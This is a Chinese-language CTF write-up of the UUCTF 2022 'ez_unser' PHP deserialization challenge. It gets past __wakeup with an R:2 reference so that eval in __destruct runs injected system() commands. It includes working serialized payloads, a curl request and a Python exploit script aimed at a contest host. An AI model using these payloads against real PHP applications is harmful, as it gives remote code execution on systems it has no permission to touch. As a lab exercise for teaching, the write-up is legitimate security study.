---
title: "[UUCTF 2022 新生赛] ez_unser：PHP 引用绕过 __wakeup，借 $b=$c 在 __destruct 里复活 eval"
date: 2026-12-14 09:47:48 +0800
categories: [CTF竞赛]
tags: [PHP反序列化, 引用绕过, __wakeup, __destruct, eval, R:2, UUCTF]
---
{% raw %}


一道把 PHP 引用（&）用到极致的反序列化题，三个坑一个比一个隐蔽。源码里 test 类只有 __destruct 一个执行点 eval($this->a)，但 __wakeup 会先把 $a 清成空，而且正则 /test":3/i 强制属性数必须是 3——经典的 CVE-2016-7124「改属性数跳过 __wakeup」这条路被彻底堵死。正解是引用：让 $a 和 $b 共享同一块内存（序列化里写 R:2 引用第 2 个值），$c 放恶意代码。这样 __wakeup 清 $a 时 $b 一起变空（无害），但紧接着 __destruct 里的 $this->b=$this->c 会把 $c 的值写进共享内存，$a 跟着「复活」，eval 执行的其实是 $c 里的代码。文章按五步拆透：为什么经典绕过失效、引用方向为什么必须是 a 有值 b 引用它（写反会 forward reference 直接 false）、序列化里 R:2 的编号怎么数、本机 PHP 5.6 跑 serialize() 验证格式的技巧、以及 s:N 长度手算错一位整条 payload 就废的坑（最终脚本用 len() 自动算）。system 只回传 stdout，报错在 stderr 被吞，所以先 ls / 发现 flag 文件被混淆成 /fffffffffflagafag，最后 curl 打过去拿 NSSCTF{This_iS_SO_SO_SO_EASY}。下次遇到 __wakeup + eval 组合，第一反应该是引用，而不是只想着 CVE。
```
 <?php
show_source(__FILE__);

###very___so___easy!!!!
class test{
    public $a;
    public $b;
    public $c;
    public function __construct(){
        $this->a=1;
        $this->b=2;
        $this->c=3;
    }
    public function __wakeup(){
        $this->a='';
    }
    public function __destruct(){
        $this->b=$this->c;
        eval($this->a);
    }
}
$a=$_GET['a'];
if(!preg_match('/test":3/i',$a)){
    die("你输入的不正确！！！搞什么！！");
}
$bbb=unserialize($_GET['a']);
你输入的不正确！！！搞什么！！
```
这道题是 PHP 反序列化 + 引用绕过  __wakeup,中间有 3 个非常隐蔽的坑,逐个给你讲透。
## 第一步:读源码,定位执行点
```php
class test{
    public $a; public $b; public $c;
    public function __wakeup(){ $this->a=''; }   // 反序列化时把 a 清空
    public function __destruct(){
        $this->b=$this->c;
        eval($this->a);                          // ★ 唯一的执行点
    }
}
$a=$_GET['a'];
if(!preg_match('/test":3/i', $a)){ die("你输入的不正确"); }
unserialize($_GET['a']);
```
三件事很明确:
- 执行点:`__destruct` 里的 `eval($this->a)`,在对象销毁时触发
- 障碍:`__wakeup` 会把 `$a` 清成空 → 直接塞代码会被清掉
- 约束:序列化串里必须出现 `test":3`(即属性个数必须为 3)
## 第二步:为什么不能用经典绕过
常见套路是 CVE-2016-7124(把 `O:4:"test":3` 的属性个数改成 4,跳过 `__wakeup`)。但这题两重拦截:
| 障碍 | 原因 |
| --- | --- |
| 正则强制 `test&#34;:3` | 属性个数写 3 以外的值直接 die |
| PHP 5.6.28 已修复该 CVE | 就算改了数量也返回 false |
## 第三步:引用绕过 `__wakeup`(核心思路)
利用 PHP 引用(Reference):让 `$a` 和 `$b` 共享同一块内存。
| 阶段 | 发生什么 |
| --- | --- |
| 反序列化 | `$a` 有值,`$b` 是引用(`R:2` 指向第 2 个属性 = `$a`),`$c` 放恶意代码 |
| `__wakeup` | `$a=''` → 因为共享,$b  也被清空(无害) |
| `__destruct` | `$b=$c` → 共享内存被写入 `$c` 的值 → $a  也变成  $c  的内容! |
| `eval($this->a)` | 执行的其实是 `$c` 里的代码! |
`__wakeup` 只清 `$a`,但 `$b` 会被 `__destruct` 重新赋值,引用关系让 `$a` 跟着复活——这就是绕过的本质。
## 第四步:构造 payload(关键坑 1:引用方向)
我一开始写反了,payload 完全无效:
```php
// ❌ 错误: a 引用 b —— 这是"向前引用"
O:4:"test":3:{s:1:"a";R:2;s:1:"b";s:1:"x";s:1:"c";s:N:"...";}
// PHP 的 unserialize 不允许向前引用 → 直接返回 false → 对象都没生成,__destruct 不触发
```
正确格式是反过来的——`$a` 先有值,`$b` 用 `R:2` 引用它(和 PHP 自己 `serialize()` 输出的格式一致):
```
O:4:"test":3:{s:1:"a";s:1:"x";s:1:"b";R:2;s:1:"c";s:33:"system('cat /fffffffffflagafag');";}
```
我是用本机 PHP(phpEnv 里正好有 5.6 版本)跑 `serialize()` 才发现这个差异的——本地验证输出 `777`,才确认格式对了。
## 第五步:执行(关键坑 2 & 3)
```bash
curl -G --data-urlencode 'a=O:4:"test":3:{s:1:"a";s:1:"x";s:1:"b";R:2;s:1:"c";s:15:"system('"'"'ls /'"'"');";}' \
  http://node5.anna.nssctf.cn:29942/
```
还有两个坑:
- s:N  长度必须分毫不差:序列化按长度截取,手算错 1 位整个 payload 就废了。我的最终脚本用 `len()` 自动算:`pwn_unser_final.py "<命令>"`
- system()  只回传 stdout:cat 一个不存在的文件时,报错在 stderr 被吞,页面看着"没输出"——所以先 `ls /` 看目录,发现 flag 文件名被混淆成 /fffffffffflagafag
## 最终利用脚本
```bash
python pwn_unser_final.py "cat /fffffffffflagafag"
# => NSSCTF{This_iS_SO_SO_SO_EASY}
```
一句话总结考点:`__wakeup` 清空属性 → 用 `R:n` 引用让另一个属性在 `__destruct` 里"复活"被清空的属性 → eval 执行。下次遇到 `__wakeup` + eval 组合,先想引用,别只想着 CVE-2016-7124。
```
import urllib.request, urllib.parse, sys

BASE = "http://node5.anna.nssctf.cn:29942"

def run(cmd):
    code = f"system('{cmd}');"
    n = len(code)   # 自动计算长度,不再手算
    p = f'O:4:"test":3:{{s:1:"a";s:1:"x";s:1:"b";R:2;s:1:"c";s:{n}:"{code}";}}'
    url = BASE + "/?a=" + urllib.parse.quote(p, safe='')
    print("[payload]", p)
    r = urllib.request.urlopen(url, timeout=15)
    body = r.read().decode(errors="replace")
    idx = body.find("</code>")
    return body[idx+7:].strip() if idx != -1 else body[-500:]

if __name__ == "__main__":
    print("[result]", run(sys.argv[1] if len(sys.argv) > 1 else "cat /fffffffffflagafag"))
```

{% endraw %}
